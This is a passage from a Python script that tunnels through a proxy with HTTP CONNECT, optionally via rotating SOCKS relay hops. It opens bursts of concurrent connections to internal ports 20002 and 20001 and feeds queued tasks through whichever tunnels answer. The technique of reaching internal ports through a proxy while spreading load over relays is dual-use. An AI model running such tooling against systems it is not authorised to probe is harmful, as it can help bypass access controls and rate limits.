                _log_followup(port, fbpath, pth, r5, "followup_fallback")
                break
    return sock, fired


def hop_worker(hop, state):
    """Burst-open windows for this hop, then drain the queues on each open."""
    combos = [("20002", "origin"), ("20002", "abs"), ("20001", "abs")]
    ci = [0]

    def try_open(slot, port, mode):
        try:
            if STAGGER_MS:
                time.sleep((slot * STAGGER_MS) / 1000.0)
            return open_window(port, mode, hop)
        except Exception:
            return None, None, None

    while not STOP.is_set() and time.time() < DEADLINE:
        # intent 9873: skip combos whose queue is already exhausted (q20002
        # finished in run 51766499079), so the remaining q20001 queue is not
        # slowed by busy-spinning on empty combos.
        active = [c for c in combos
                  if state[c[0]]["idx"] < len(state[c[0]]["items"])]
        if not active:
            break
        qname, mode = active[ci[0] % len(active)]
        ci[0] += 1
        port = int(qname)
        opened = [None] * BURST_K
        ths = []
        for i in range(BURST_K):
            def _t(i=i, port=port, mode=mode):
                opened[i] = try_open(i, port, mode)
            t = threading.Thread(target=_t, daemon=True)
            t.start()
            ths.append(t)
        for t in ths:
            t.join(timeout=OUTER_TIMEOUT + HEAD_TIMEOUT + RESP_TIMEOUT + 4)
        for o in opened:
            if o is not None and o[0] is not None:
                sock, rec, first_resp = o
                with LOCK:
                    COUNTS["windows"] += 1
                    wnum = COUNTS["windows"]
                rec.update({"phase": "window_open", "wnum": wnum})
                log(rec)
                save_state(state, tag="window")
                d = threading.Thread(target=_drain,
                                     args=("hop:" + hop, sock, mode, state,
                                           qname, first_resp), daemon=True)
                d.start()
        time.sleep(0.02)


def open_window(port, mode, hop):
    """One window attempt.  Relaxed gate: any HTTP response is a window candidate.
    Returns (sock, record, http_resp) or (None, record, None)."""
    rec = {"phase": "win_try", "port": port, "mode": mode,
           "hop": hop or "direct"}
    s = None
    try:
        _count("win_attempts")
        s = socks_open(hop) if hop else socket.create_connection(
            (IP, PROXY_PORT), timeout=OUTER_TIMEOUT)
        s.settimeout(HEAD_TIMEOUT)
        s.sendall(build_window_request(port, mode))
        buf = recv_head(s, HEAD_TIMEOUT)
        if b"\r\n\r\n" not in buf:
            rec["kind"] = "no_head"
            rec["head_len"] = len(buf)
            _count("no_head")
            s.close()
            return None, rec, None
        chead, _, rest = buf.partition(b"\r\n\r\n")
        cfirst = chead.split(b"\r\n", 1)[0].decode("latin1", "replace")
        rec["connect"] = cfirst[:120]
        if " 200" not in cfirst:
            rec["kind"] = "connect_non200"
            _count("connect_non200")
            s.close()
            return None, rec, None
        _count("connect_200")
        r, _ = read_one_http(s, rest, RESP_TIMEOUT)
        if r is None:
            # CONNECT 200 header only.  The 39B "HTTP/1.1 200 Connection
            # established\r\n\r\n" hollow is logged explicitly.
            if len(buf) - len(chead) <= 4 and not rest:
                rec["kind"] = "hollow39"
                _count("hollow39")
            else:
                rec["kind"] = "no_http_resp"
            rec["head_len"] = len(buf)
            s.close()
            return None, rec, None
        _count("http_resp")
        b = r.get("body") or b""
        rec["status"] = r.get("status")
        rec["blen"] = len(b)
        rec["sha8"] = sha8(b)
        rec["anchor"] = b"release-54" in b
        rec["hdrs"] = _hdr_summary(r)
        rec["prefix"] = b[:160].decode("latin1", "replace").replace("\n", "\\n")
        rec["kind"] = "window_candidate"
        return s, rec, r
    except Exception as exc:
        rec["kind"] = "err"
        rec["err"] = "%s: %s" % (type(exc).__name__, str(exc)[:120])
        _count("timeout")
        try:
            if s is not None:
                s.close()
        except Exception:
            pass
        return None, rec, None


def state_ticker(state):
    while not STOP.is_set() and time.time() < DEADLINE:
        time.sleep(STATE_EVERY_S)
        save_state(state, tag="tick")


def load_resume():
    idx = {"20002": 0, "20001": 0}
    src = None
    try:
        if STATE_PATH.exists():
            d = json.loads(STATE_PATH.read_text())
            idx["20002"] = int(d.get("q20002_idx", 0) or 0)
            idx["20001"] = int(d.get("q20001_idx", 0) or 0)
            src = "state_9913.json"
    except Exception:
        pass
    env = os.environ.get("RESUME_IDX", "")
    if env:
        for part in env.split(","):
            if ":" in part:
                k, v = part.split(":", 1)
                if k.strip() in idx:
                    try:
                        idx[k.strip()] = int(v)
                        src = "env"
                    except Exception:
                        pass
    return idx, src


def main():
    global OUTF, HOPS
    OUTF = open(OUT, "a")
    if not USE_EXTRA_HOPS:
        HOPS = PRIMARY_HOPS
    queues = build_queues()
    resume, rsrc = load_resume()
    state = {k: {"items": v, "idx": min(resume.get(k, 0), len(v))}
             for k, v in queues.items()}
    log({"phase": "start", "nonce": BASE_NONCE,
         "runner": os.environ.get("RUNNER_NAME"),
         "hops_n": len(HOPS), "hops": HOPS,
         "burst_k": BURST_K, "outer_timeout": OUTER_TIMEOUT,
         "head_timeout": HEAD_TIMEOUT, "resp_timeout": RESP_TIMEOUT,
         "tasks": sum(len(v) for v in queues.values()),
         "resume_from": rsrc or "fresh",
         "resume_idx": {k: state[k]["idx"] for k in state},
         "deadline_s": round(DEADLINE - time.time(), 1)})
    save_state(state, tag="start")
    ticker = threading.Thread(target=state_ticker, args=(state,), daemon=True)
    ticker.start()
    ths = [threading.Thread(target=hop_worker, args=(hp, state), daemon=True)
           for hp in HOPS]
    for t in ths:
        t.start()
    for t in ths:
        t.join(timeout=max(1.0, DEADLINE - time.time() + 15))
    STOP.set()
    total = sum(len(v) for v in queues.values())
    processed = sum(state[k]["idx"] for k in state)
    summary = {"nonce": BASE_NONCE, "tasks": total, "processed": processed,
               "q20002_idx": state["20002"]["idx"],
               "q20001_idx": state["20001"]["idx"],
               "q20002_len": len(state["20002"]["items"]),
               "q20001_len": len(state["20001"]["items"]),
               "counts": dict(COUNTS),
               "completed": processed >= total,
               "resume_from": rsrc or "fresh",
               "hops_n": len(HOPS)}
    save_state(state, tag="summary")
    print("SUMMARY_9913 " + json.dumps(summary, ensure_ascii=False), flush=True)
    log({"phase": "summary", **summary})


if __name__ == "__main__":
    main()
